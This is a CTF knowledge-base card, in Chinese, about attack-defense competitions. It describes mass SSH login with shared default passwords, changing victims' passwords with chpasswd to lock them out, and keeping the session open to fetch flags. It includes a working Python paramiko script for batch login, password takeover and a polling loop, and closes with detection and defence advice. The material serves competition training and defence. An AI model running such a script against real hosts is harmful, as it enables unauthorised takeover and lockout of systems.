---
id: ctf-web-awd-ssh-default-cred-batch-chpass-session-keep
title: AWD 同构靶机默认 SSH 口令批量登录改密抢占：一次登录后保持同一 SSH 会话循环取 flag，改密不断线（重登才会失败）
type: scenario
domain: ctf
path: ctf/web
technique: awd-ssh-default-cred-batch-chpass-session-keep
tags:
- ctf
- awd
- ssh
- weak-password
- batch
- session
- credential
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1499
  verified_at: '2026-12-22T02:41:47+08:00'
  notes: 已对照原文（纯文本）核对：默认 SSH 口令全场相同、masscan 发现、批量脚本改密并误改本队另一用户、flag 需在靶机访问固定 HTTP 接口、首次登录后保持同一 SSH 会话循环取 flag 而不要每次重登（改密不影响已建会话，除非 sshd 或主机重启）均与原文一致；chpasswd 与循环 curl 为原文思路的等价实现，卡内已注明按赛制取舍。原文无版本与 CVE，未设 affected_versions 且 cve=[]；dedup 判 new（related 为固定密钥 HTTP 载荷重放，非同链）；无赛事/题目/队伍名入卡；未实测。
url: /docs/ctf/web/ctf-web-awd-ssh-default-cred-batch-chpass-session-keep/
draft: false
kb_aliases:
- AWD SSH 默认密码批量改密
- 同构靶机 SSH 弱口令
- SSH session 保持 改密不掉线
- 批量登录 循环 get flag
- 一次登录长连接取 flag
---

## 一句话结论

AWD 攻防赛里各队靶机同构、主办方下发的默认系统口令往往全场相同：用脚本按网段批量 SSH 登录并修改口令可抢占对手靶机；关键经验是首次登录成功后不要断开，在同一个 SSH 会话里循环访问本机 flag 接口（如 `curl http://<flag-host>:8000/flag`），因为改口令不影响已建立的会话，只有重启 sshd/主机或会话断开后重登才会失败。

## 原理

- **同构 + 共享默认口令**：AWD 各队靶机镜像一致，主办方纸条/环境说明给出的用户名密码（原文为 ubuntu/openstack 一类）每队相同，批量 SSH 登录不需要爆破。
- **拓扑预判**：赛前不给拓扑时先 `masscan -p 80 172.16.0.0/24` 做主机发现；每队占一个 C 段、靶机 IP 落在固定大段（原文 172.16.0.150-205），同题 IP 末段按队号取模可推算对手主机。
- **flag 需在本机取**：赛制规定在靶机上访问固定内网 HTTP 接口（`http://172.16.0.30:8000/flag`）才返回 flag，不是本地文件；所以拿到 SSH（或 RCE）这种主机级访问才能取 flag，任意文件读取拿不到。
- **改密抢占**：登录后立即改掉该账号口令，对手用默认口令就无法再运维自己的机器（原文称“吊打全场”）；注意可能误改本队主机（同队存在纸条外账号）。
- **会话与口令相互独立**：SSH 认证只在建立连接时做一次，之后改口令不影响已有会话；因此“改密后继续用旧连接”有效，而“每次取完就断线重连”的写法一旦对方申请重置/改密就再也登不上——原文第一版脚本正是每次取 flag 后断开会话，丢了大量机会；正确做法是单次登录后长连接循环取 flag（除非 sshd 重启或主机重启）。
- **脚本工程**：输入/输出文件格式一致形成日志链可多次续跑；一次登录长期维护会话本身也是一种权限维持。

## 触发条件

- AWD 赛制，各队靶机同构且默认系统账号口令相同（或弱口令可猜）。
- 攻击机与各队靶机网络互通，22 端口可达，允许口令登录。
- 判分要求登录靶机后访问本机 flag 接口（主机级权限才可取）。
- 靶机在比赛中未强制要求首次登录改密/未禁用口令登录。

## 利用步骤

1. `masscan`/端口扫描发现存活主机（80/22），按队伍网段整理目标列表。
2. 用主办方下发的默认账号口令（或常见弱口令）批量尝试 SSH 登录（paramiko/sshpass 均可）。
3. 登录成功后：按赛制取舍是否立即 `chpasswd` 改口令抢占；先确认不是本队主机。
4. 保持该连接不退出，在会话内循环执行 `curl -s http://<flag-host>:<port>/flag`，解析响应并提交平台。
5. 会话若断开重登会因口令已改/被重置而失败——所以尽量维持长连接；脚本把已成功主机记入输入/输出同格式日志便于续跑。

## PoC

```python
import paramiko, time

HOSTS = [f"172.16.0.{i}" for i in range(150, 206)]   # 目标段（占位）
USER, OLD, NEW = "ubuntu", "<default-pass>", "<new-pass>"
FLAG = "http://172.16.0.30:8000/flag"

for h in HOSTS:
    try:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(h, username=USER, password=OLD, timeout=3)
    except Exception:
        continue
    _, out, _ = c.exec_command("echo %s:%s | chpasswd" % (USER, NEW))  # 抢占改密（按赛制取舍）
    out.read()
    while True:                       # 同一会话循环取 flag，不断线
        _, out, _ = c.exec_command("curl -s %s" % FLAG)
        print(h, out.read().strip())
        time.sleep(30)
```

## 变体与关联

- 关联：[[ctf-web-awd-shared-secret-batch-replay]]（同构靶机共享固定口令/密钥的 HTTP 层批量重放，如固定 Shiro key；本卡是 SSH 层默认口令 + 改密 + 会话保持）、[[ctf-web-awd-harvest-reuse-opponent-webshell]]（从日志收割对手 webshell 批量复用）。
- 变体：无 SSH 时用已拿到的 RCE 反弹 shell 批量接管；原文用 Web/Pwn 反弹 shell 后写 crontab 做批量维持。
- 边界：每队口令随机化、首次登录强制改密、禁用口令登录（只允许密钥）或限制来源网段时失效；改密占坑是否合规依赛制；不要误伤本队主机。

## 检测与防御

- 赛制/运维：给每队生成独立随机口令；首次登录强制改密；禁用口令登录改密钥；限制 SSH 来源为本站队伍网段；审计同源批量 SSH 登录与长连接。
- 参赛方：发现被改密及时申请重置；把 flag 获取设计为必须利用漏洞而非系统登录可降低“改密即胜”的收益。
- 检测：同一来源在短时间内对同网段多主机 SSH 认证；登录后立刻执行 chpasswd；长期不交互仅周期 curl 的长会话。
